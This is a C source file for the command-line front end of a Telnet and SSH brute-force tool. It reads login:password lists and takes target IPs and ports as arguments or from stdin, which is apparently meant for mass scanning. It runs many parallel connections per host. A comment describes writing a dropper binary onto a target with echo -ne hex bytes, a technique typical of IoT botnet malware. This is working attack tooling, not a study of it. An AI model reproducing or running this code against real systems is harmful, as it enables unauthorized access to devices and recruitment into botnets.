
#define _CRT_SECURE_NO_WARNINGS
#pragma warning(disable: 4996)

#if	defined(_WIN32)	|| defined(_WIN64)
# if  defined(_WINDOWS_) &&	!defined(_WINSOCK2API_)
#  error "Must stay	before windows.h!"
# endif
# include <winsock2.h>
# include <ws2tcpip.h>
# include <ws2def.h>
# include <ws2ipdef.h>
# include <wchar.h>

#define	gai_strerror gai_strerrorA



#define	SHUT_RD	   SD_RECEIVE
#define	SHUT_WR	   SD_SEND
#define	SHUT_RDWR  SD_BOTH

# pragma comment(lib, "Ws2_32.lib")
# pragma comment(lib, "Mswsock.lib")


# ifndef WSA_VERSION
#  define WSA_VERSION MAKEWORD(2, 2)
# endif

# include <io.h>

static LPWSADATA __init_wsa() {
	static WSADATA wd;
	WSAStartup(WSA_VERSION, &wd);
	return &wd;
}

//static struct _wsa_data
//{
//	LPWSADATA wsa;
//	_wsa_data()
//	{
//		static WSADATA wd;
//		WSAStartup(WSA_VERSION, &wd);
//		wsa = &wd;
//	}
//	~_wsa_data()
//	{
//		WSACleanup();
//	}
//} wsa_data;


#define	MSG_NOSIGNAL 0
#else
# include <stdio.h>
# include <sys/types.h>
# include <sys/socket.h>
# include <netinet/in.h>
# include <arpa/inet.h>
# include <netdb.h>
# include <unistd.h>
# include <poll.h>
# include <sys/ioctl.h>
# include <fcntl.h>
# include <unistd.h>
# include <sys/wait.h>
# include <netinet/tcp.h> //Provides declarations for tcp header
# include <netinet/ip.h>  //Provides declarations for ip header
# include <sys/eventfd.h>
# include <poll.h>
# define closesocket(socket)  close(socket)

#endif



#include <stdio.h>
#include <stdlib.h> 
#include <string.h>
#include <stdint.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdint.h>
#include <time.h>
#include <stdint.h>
#include <signal.h>


#include "ssh.h"
#include "main.h"
#include "utils.h"
#include "telnet.h"




typedef union conn_addr_t {
	//struct sockaddr         addr;
	struct sockaddr_in      inet4;
	struct sockaddr_in6     inet6;
} conn_addr_t;

static int parse_auth_file(char*file);
static int parse_auth_line(char* str_line);
static void stdin_read_worker(void* data);
static void stdout_write_worker(void* data);


int count_auth = 0;
scanner_auth* auths = NULL;

int count_ssh_ports = 0;
uint16_t* ssh_ports = NULL;

int count_telnet_ports = 0;
uint16_t* telnet_ports = NULL;

int count_ssh_idents = 0;
char** ssh_idents = NULL;



int is_result_numeric_ip = 0;

int is_print_mes_not_brut = 0;

int is_print_id_by_user = 0;

char* target_address = NULL;

int is_have_target_address = 0;


static int stdin_buf_len = 8192;
static char* stdin_buf = NULL;
static file_descriptor_t have_stdin_event = INVALID_FD;
static file_descriptor_t continue_read_stdin = INVALID_FD;
static int is_stdin_eof = 0;


typedef struct stdout_list_t {
	struct stdout_list_t* next;
	char text[1];
} stdout_list_t;

static stdout_list_t* last_stdout = NULL, *first_stdout= NULL;
static volatile int stdout_list_locker;
static volatile int count_in_stdout_fifo = 0;
static file_descriptor_t have_stdout_event = INVALID_FD;

//echo -ne 'hex' [>]> path/FN_DROPPER
//echo -ne "\x66\x6f\x6f" > byte_file

// -r -l "hello:world" -pt 23 -pt 2323 -ps 22 -ps 2222 -et 9 -es 9 -a 192.168.1.1 -n -c "C:\Users\I\Documents\Visual Studio 2015\Projects\BrutTelnet\pass.txt"
int main(int argc, char* argv[]) {

	srand(time(NULL));

	util_atomic_lock_init(&stdout_list_locker);

#if defined(_WIN32) || defined(_WIN64)
	__init_wsa();
#endif
	__utils_init();
	__ssh_init();

	//conn_addr_t target_addr;
	
	int is_recive_ip_port_from_stdin = 0;
	char* login_pass_file = NULL;

	if (argc <= 1) {
lbl_help:
		printf(
			"Usage: <program name> [option1 ... option n]\n"
			"Telnet, SSH brutforce.\n"
			" Options:\n"
			" -a <ip address> target ip address\n"
			" -ps <port> target SSH port\n"
			" -pt <port> target TELNET port\n"
			" -r Brut target recived ip,port from stdin (format \"1.2.3.4 22\")\n"
			" -m <count> maximum count telnet and ssh connections(default 256)\n"
			" -et <count> count parralel conn on each telnet host\n"
			" -es <count> count parralel conn on each SSH host\n"
			" -c <login:pass file> use pass file where login:pass format\n"
			" -l <login:pass> login:pass line for brutforce\n"
			" -n print result numeric IP instead hostname\n"
			" -s print message when SSH/TELNET port not bruted\n"
			" -b use id from command line for print fail or success(used with -s)\n"
			" -i <ident string> use SSH identification\n"
			" -h Show this help\n"
			"\n"
			" Example: -r -pt 23 -pt 2323 -ps 22 -ps 2222 -et 9 -es 9 -n -c ~/pass.txt\n"
		);
		return 1;
	}

	for (int i = 1; i < argc; i++) {
		if (strcmp(argv[i], "-ps") == 0) {
			i++;
			if (i >= argc) {
				printf("Invalid argument (SSH port)\n");
				goto lbl_help;
			}

			ssh_ports = (uint16_t*)realloc(ssh_ports, sizeof(ssh_ports[0]) * (count_ssh_ports + 2));
			int p = atoi(argv[i]);
			if((p <= 0) || (p > 0xffff)) {
				printf("Invalid argument (SSH port)\n");
				goto lbl_help;
			}
			ssh_ports[count_ssh_ports] = p;
			count_ssh_ports++;
		} else if (strcmp(argv[i], "-pt") == 0) {
			i++;
			if (i >= argc) {
				printf("Invalid argument (telnet port)\n");
				goto lbl_help;
			}

			telnet_ports = (uint16_t*)realloc(telnet_ports, sizeof(telnet_ports[0]) * (count_telnet_ports + 2));
			int p = atoi(argv[i]);
			if ((p <= 0) || (p > 0xffff)) {
				printf("Invalid argument (telnet port)\n");
				goto lbl_help;
			}
			telnet_ports[count_telnet_ports] = p;
			count_telnet_ports++;
		} else if (strcmp(argv[i], "-a") == 0) {
			i++;
			if (i >= argc) {
				printf("Invalid argument (ip address)\n");
				goto lbl_help;
			}
			//if (str_to_sockaddr(argv[i], &target_addr) == -1) {
			//	printf("Invalid argument (ip address)\n");
			//	goto lbl_help;
			//}

			target_address = argv[i];
			is_have_target_address = 1;
		} else if (strcmp(argv[i], "-r") == 0) {
			is_recive_ip_port_from_stdin = 1;
		} else if (strcmp(argv[i], "-m") == 0) {
			i++;
			if (i >= argc) {
				printf("Invalid argument (maximum telnet and ssh connections)\n");
				goto lbl_help;
			}
			max_conn_count = atoi(argv[i]);
			if ((max_conn_count <= 0) || (max_conn_count > 6000)) {
				printf("Invalid argument (maximum telnet and ssh connections)\n");
				goto lbl_help;
			}
		} else if (strcmp(argv[i], "-c") == 0) {
			i++;
			if (i >= argc) {
				printf("Invalid argument (login pass file)\n");
				goto lbl_help;
			}
			login_pass_file = argv[i];
			if (parse_auth_file(login_pass_file) == -1) {
				printf("Invalid argument (login pass file)\n");
				goto lbl_help;
			}
		} else if (strcmp(argv[i], "-l") == 0) {
			i++;
			if (i >= argc) {
				printf("Invalid argument (login:pass line)\n");
				goto lbl_help;
			}
			if(parse_auth_line(argv[i]) == -1) {
				printf("Invalid argument (login:pass line)\n");
				goto lbl_help;
			}
		} else if (strcmp(argv[i], "-et") == 0) {
			i++;
			if (i >= argc) {
				printf("Invalid argument (count parralel conn telnet)\n");
				goto lbl_help;
			}
			telnet_count_conn_on_each_host = atoi(argv[i]);
			if ((telnet_count_conn_on_each_host <= 0) || (telnet_count_conn_on_each_host > 6000)) {
				printf("Invalid argument (count parralel conn telnet)\n");
				goto lbl_help;
			}
		} else if (strcmp(argv[i], "-es") == 0) {
			i++;
			if (i >= argc) {
				printf("Invalid argument (count parralel conn SSH)\n");
				goto lbl_help;
			}
			ssh_count_conn_on_each_host = atoi(argv[i]);
			if ((ssh_count_conn_on_each_host <= 0) || (ssh_count_conn_on_each_host > 6000)) {
				printf("Invalid argument (count parralel conn SSH)\n");
				goto lbl_help;
			}
		} else if (strcmp(argv[i], "-n") == 0) {
			is_result_numeric_ip = 1;
		} else if (strcmp(argv[i], "-s") == 0) {
			is_print_mes_not_brut = 1;
		} else if (strcmp(argv[i], "-b") == 0) {
			is_print_id_by_user = 1;
		} else if (strcmp(argv[i], "-i") == 0) {
			i++;
			if (i >= argc) {
				printf("Invalid argument (identification for SSH\n");
				goto lbl_help;
			}

			ssh_idents = (char**)realloc(ssh_idents, sizeof(ssh_idents[0]) * (count_ssh_idents + 2));
			ssh_idents[count_ssh_idents] = malloc(strlen(argv[i]) + 4);
			strcpy(ssh_idents[count_ssh_idents], argv[i]);
			int l = strlen(argv[i]);
			ssh_idents[count_ssh_idents][((SCANNER_WRBUF_SIZE - 4) < l) ? (SCANNER_WRBUF_SIZE - 4) : l] = '\0';
			count_ssh_idents++;
		} else if (strcmp(argv[i], "-h") == 0) {
			goto lbl_help;
		}
	}

	if (count_auth <= 0) {
		printf("Invalid argument (not have login:pass file or string line)\n");
		goto lbl_help;
	}
	if((count_ssh_ports <= 0) && (count_telnet_ports <= 0)) {
		printf("Invalid argument (not have SSH and telnet ports, \"-ps\" and \"-pt\" arguments)\n");
		goto lbl_help;
	}


	if (is_recive_ip_port_from_stdin) {
		is_have_target_address = 0;
		target_address = NULL;
		stdin_buf = (char*)malloc(stdin_buf_len);
		have_stdin_event = event_create();
		continue_read_stdin = event_create();
		have_stdout_event = event_create();
		thread_create(stdin_read_worker, NULL);
		thread_create(stdout_write_worker, NULL);
		telnet_ssh_main_loop();
		/* Not reached */
		return 0;
	}

	if (target_address == NULL) {
		printf("Invalid argument (not have address)\n");
		goto lbl_help;
	}

	/* Brut address from program argument*/

	stdin_buf = (char*)malloc(stdin_buf_len);
	have_stdin_event = event_create();
	continue_read_stdin = event_create();
	have_stdout_event = event_create();
	thread_create(stdout_write_worker, NULL);
	
	telnet_ssh_main_loop();

	return 0;
}

int nonblock_stdin_gets(char* dest, int dest_len) {
	int l;
	if (event_is_set(have_stdin_event, 0) == 1) {
		if (dest_len <= 0) {
			l = dest_len;
		} else {
			for (l = 0; stdin_buf[l] != '\0'; l++);
			if (l > dest_len)
				l = dest_len - 1;
			memcpy(dest, stdin_buf, l);
			dest[l] = '\0';
		}
		event_reset(have_stdin_event);
		event_set(continue_read_stdin);
		return l;
	}
	return -1;
}

int nonblock_stdin_ready_to_gets() {
	return event_is_set(have_stdin_event, 0) == 1;
}

int nonblock_stdin_eof() {
	return util_atomic_load(&is_stdin_eof);
} 

static void stdin_read_worker(void* data) {
	while (1) {
		if (fgets(stdin_buf, stdin_buf_len - 1, stdin) == NULL) {
			//Is have eof
			util_atomic_store(&is_stdin_eof, 1);
			stdin_buf[0] = '\0';
			sleep_millisec(200);
			continue;
		}
		stdin_buf[stdin_buf_len - 1] = '\0';

		event_set(have_stdin_event);
		event_is_set(continue_read_stdin, 0x7fffffff);
		event_reset(continue_read_stdin);
	}
}

int nonblock_printf(const char *fmt, ...) {
	va_list args;
	char buf[8192];
	int len;
	va_start(args, fmt);
	len = vsnprintf(buf, sizeof(buf), fmt, args);
	nonblock_puts(buf);
	va_end(args);
	return len;
}

void nonblock_puts(char* str) {
	size_t len = 0;
	for (; str[len] != '\0'; len++);
	stdout_list_t* new_str = malloc(sizeof(stdout_list_t) + len + 2);
	memcpy(new_str->text, str, len + 1);
	new_str->next = NULL;

	util_atomic_lock_write(&stdout_list_locker);
	if (last_stdout != NULL)
		last_stdout->next = new_str;
	last_stdout = new_str;
	if (first_stdout == NULL)
		first_stdout = new_str;
	count_in_stdout_fifo++;
	util_atomic_unlock_write(&stdout_list_locker);

	event_set(have_stdout_event);
}

void nonblock_stdout_flush() {
	while (util_atomic_load(&count_in_stdout_fifo) > 0)
		sleep_millisec(20);
}

int stdout_fifo_len() {
	return util_atomic_load(&count_in_stdout_fifo);
}

static void stdout_write_worker(void* data) {
	stdout_list_t* cur_out = NULL;

	while (1) {
		util_atomic_lock_write(&stdout_list_locker);
		if ((cur_out = first_stdout) != NULL) {
			if ((first_stdout = first_stdout->next) == NULL)
				last_stdout = NULL;
			count_in_stdout_fifo--;
		}
		util_atomic_unlock_write(&stdout_list_locker);
		if (cur_out != NULL) {
			printf("%s", cur_out->text);
			free(cur_out);
			fflush(stdout);
		} else {
			event_is_set(have_stdout_event, 0x7fffffff);
			event_reset(have_stdout_event);
		}
	}
}

static int parse_auth_file(char*file) {
	int readed_count = 0;
	FILE* f = fopen(file, "rb");
	if (f == NULL) {
		return -1;
	}

	fseek(f, 0, SEEK_END);
	long f_size = ftell(f);
	fseek(f, 0, SEEK_SET);
	if (f_size <= 0) {
		fclose(f);
		return 0;
	}
	char* buf = (char*)malloc(f_size + 2);
	fread(buf, sizeof(char), f_size, f);
	fclose(f);
	char*c = buf, *m = buf + f_size, t,*login, *pass;

	for (; (c < m); readed_count++) {
		login = c;
		for (; (c < m) && (*c != ':') && (*c != '\n') && (*c != '\r'); c++);
		t = *c;
		*c = '\0';

		auths = (struct scanner_auth*)realloc(auths, sizeof(struct scanner_auth) * (count_auth + 2));
		auths[count_auth].username = strdup(login);
		auths[count_auth].username_len = strlen(auths[count_auth].username);

		*c = t;
		if ((c < m) && (*c == ':'))
			c++;
		pass = c;
		for (; (c < m) && (*c != '\n') && (*c != '\r'); c++);
		t = *c;
		*c = '\0';
		auths[count_auth].password = strdup(pass);
		auths[count_auth].password_len = strlen(auths[count_auth].password);
		*c = t;
		count_auth++;
		for (; (c < m) && ((*c == '\n') || (*c == '\r')); c++);
	}
	free(buf);
	return readed_count;
}

static int parse_auth_line(char* str_line) {
	char*c = str_line, *m = str_line + strlen(str_line), t, *login, *pass;
	login = c;
	for (; (c < m) && (*c != ':') && (*c != '\n') && (*c != '\r'); c++);
	t = *c;
	*c = '\0';

	auths = (struct scanner_auth*)realloc(auths, sizeof(struct scanner_auth) * (count_auth + 2));
	auths[count_auth].username = strdup(login);
	auths[count_auth].username_len = strlen(auths[count_auth].username);

	*c = t;
	for (; (c < m) && ((*c == ':') || (*c == '\n') || (*c == '\r')); c++);
	pass = c;
	for (; (c < m) && (*c != '\n') && (*c != '\r'); c++);
	t = *c;
	*c = '\0';
	auths[count_auth].password = strdup(pass);
	auths[count_auth].password_len = strlen(auths[count_auth].password);
	*c = t;
	count_auth++;
	return 1;
}
